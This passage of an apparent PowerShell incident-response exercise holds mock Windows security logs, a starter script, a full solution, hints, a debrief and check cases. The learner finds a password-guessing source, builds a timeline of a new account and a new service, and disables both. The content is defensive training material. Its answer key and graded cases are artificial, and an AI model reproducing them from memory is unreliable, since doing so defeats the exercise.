  {"TimeCreated": "2025-03-14T02:20:00Z", "Id": 4720, "LogName": "Security", "ProviderName": "Microsoft-Windows-Security-Auditing", "Level": 0, "LevelDisplayName": "Information", "Message": "A user account was created.\n\nSubject:\n\tAccount Name:\t\tjlee\n\nNew Account:\n\tAccount Name:\t\tintern01"}
]
```

```file /host/ps/Get-LocalUser.json
[
  {"Name": "Administrator", "Enabled": false, "Description": "Built-in account for administering the computer/domain"},
  {"Name": "deploy", "Enabled": true, "Description": "Deployment account"},
  {"Name": "intern01", "Enabled": true, "Description": "Summer intern"},
  {"Name": "svc_update", "Enabled": true, "Description": ""}
]
```

```file /host/ps/Get-Service.json
[
  {"Name": "Spooler", "DisplayName": "Print Spooler", "Status": "Running", "StartType": "Automatic"},
  {"Name": "WinUpdateSvc", "DisplayName": "WinUpdateSvc", "Status": "Running", "StartType": "Automatic"}
]
```

```file /host/ps/Get-WinEvent.json case=repelled
[
  {"TimeCreated": "2025-03-15T01:02:05Z", "Id": 4624, "LogName": "Security", "ProviderName": "Microsoft-Windows-Security-Auditing", "Level": 0, "LevelDisplayName": "Information", "Message": "An account was successfully logged on.\n\nLogon Information:\n\tLogon Type:\t\t2\n\nNew Logon:\n\tAccount Name:\t\tana\n\nNetwork Information:\n\tSource Network Address:\t-"},
  {"TimeCreated": "2025-03-15T01:00:09Z", "Id": 4625, "LogName": "Security", "ProviderName": "Microsoft-Windows-Security-Auditing", "Level": 0, "LevelDisplayName": "Information", "Message": "An account failed to log on.\n\nSubject:\n\tAccount Name:\t\t-\n\nAccount For Which Logon Failed:\n\tAccount Name:\t\troot\n\nNetwork Information:\n\tSource Network Address:\t198.51.100.99"},
  {"TimeCreated": "2025-03-15T01:00:05Z", "Id": 4625, "LogName": "Security", "ProviderName": "Microsoft-Windows-Security-Auditing", "Level": 0, "LevelDisplayName": "Information", "Message": "An account failed to log on.\n\nSubject:\n\tAccount Name:\t\t-\n\nAccount For Which Logon Failed:\n\tAccount Name:\t\tAdministrator\n\nNetwork Information:\n\tSource Network Address:\t198.51.100.99"}
]
```

## starter

```powershell starter
function Get-EventField {
    param($Record, [string]$Label)
    [regex]::Matches($Record.Message, "${Label}:\s+([^\r\n]+)") | ForEach-Object { $_.Groups[1].Value.Trim() }
}

$security = Get-WinEvent -FilterHashtable @{ LogName = "Security" }
$system = Get-WinEvent -FilterHashtable @{ LogName = "System" } -ErrorAction SilentlyContinue

# 1. Who failed the most? (Get-EventField $e "Source Network Address")
# 2. Build the timeline from the attacker's first successful logon.
# 3. Contain.
```

## solution

```powershell solution
function Get-EventField {
    param($Record, [string]$Label)
    [regex]::Matches($Record.Message, "${Label}:\s+([^\r\n]+)") | ForEach-Object { $_.Groups[1].Value.Trim() }
}

$security = Get-WinEvent -FilterHashtable @{ LogName = "Security" }
$system = Get-WinEvent -FilterHashtable @{ LogName = "System" } -ErrorAction SilentlyContinue
$all = @($security) + @($system) | Where-Object { $_ } | Sort-Object TimeCreated

$top = $all | Where-Object Id -eq 4625 |
    ForEach-Object { Get-EventField $_ "Source Network Address" } |
    Group-Object | Sort-Object Count -Descending | Select-Object -First 1
$attacker = $top.Name
"Attacker: $attacker ($($top.Count) failed logons)"

$first = $all | Where-Object { $_.Id -eq 4624 -and (Get-EventField $_ "Source Network Address") -eq $attacker } | Select-Object -First 1
if (-not $first) {
    "No successful logon from the attacker"
    return
}

$accounts = @()
$services = @()
foreach ($e in $all | Where-Object { $_.TimeCreated -ge $first.TimeCreated }) {
    $time = $e.TimeCreated.ToString("HH:mm:ss")
    switch ($e.Id) {
        4624 {
            if ((Get-EventField $e "Source Network Address") -eq $attacker) {
                $account = @(Get-EventField $e "Account Name")[-1]
                "$time 4624 logon type $(Get-EventField $e 'Logon Type') as $account"
            }
        }
        4720 {
            $name = @(Get-EventField $e "Account Name")[-1]
            $accounts += $name
            "$time 4720 account created: $name"
        }
        4732 {
            "$time 4732 $(@(Get-EventField $e 'Account Name')[-1]) added to $(Get-EventField $e 'Group Name')"
        }
        7045 {
            $name = Get-EventField $e "Service Name"
            $services += $name
            "$time 7045 service installed: $name ($(Get-EventField $e 'Service File Name'))"
        }
    }
}

foreach ($name in $accounts) {
    Disable-LocalUser -Name $name
    "Disabled account $name"
}
foreach ($name in $services) {
    Stop-Service -Name $name
    Set-Service -Name $name -StartupType Disabled
    "Stopped service $name"
}
```

```powershell tail
"--- state"
Get-LocalUser | ForEach-Object { "$($_.Name) enabled=$($_.Enabled)" }
Get-Service | ForEach-Object { "$($_.Name) $($_.Status) $($_.StartType)" }
```

## hints

- Put both logs in one list and sort it: `@($security) + @($system) | Sort-Object TimeCreated`.
- The attacker is the most common `Source Network Address` among 4625 events: `Group-Object`, then `Sort-Object Count -Descending`.
- The timeline starts at the attacker's first 4624. Only events at or after that time matter, so the 02:20 account (a normal hire) is not touched.
- In 4624, 4720 and 4732 messages the account you want is the **last** `Account Name` (the first is the Subject): `@(Get-EventField $e "Account Name")[-1]`.
- `switch ($e.Id) { 4720 { ... } }` keeps the per-ID handling tidy.

## debrief

Password guessing over RDP (logon type 10), a new account, membership of Administrators and a new auto-start service: four events, four ATT&CK techniques (T1110, T1136.001, T1098, T1543.003), and the order matters as much as the events. Containment by disabling rather than deleting keeps the evidence. Next in a real incident: reset `deploy`'s password, block the source address, image the host and hunt for the same service name across the fleet.

## check

- case main: The night of the intrusion
- case repelled: An attack that did not get in
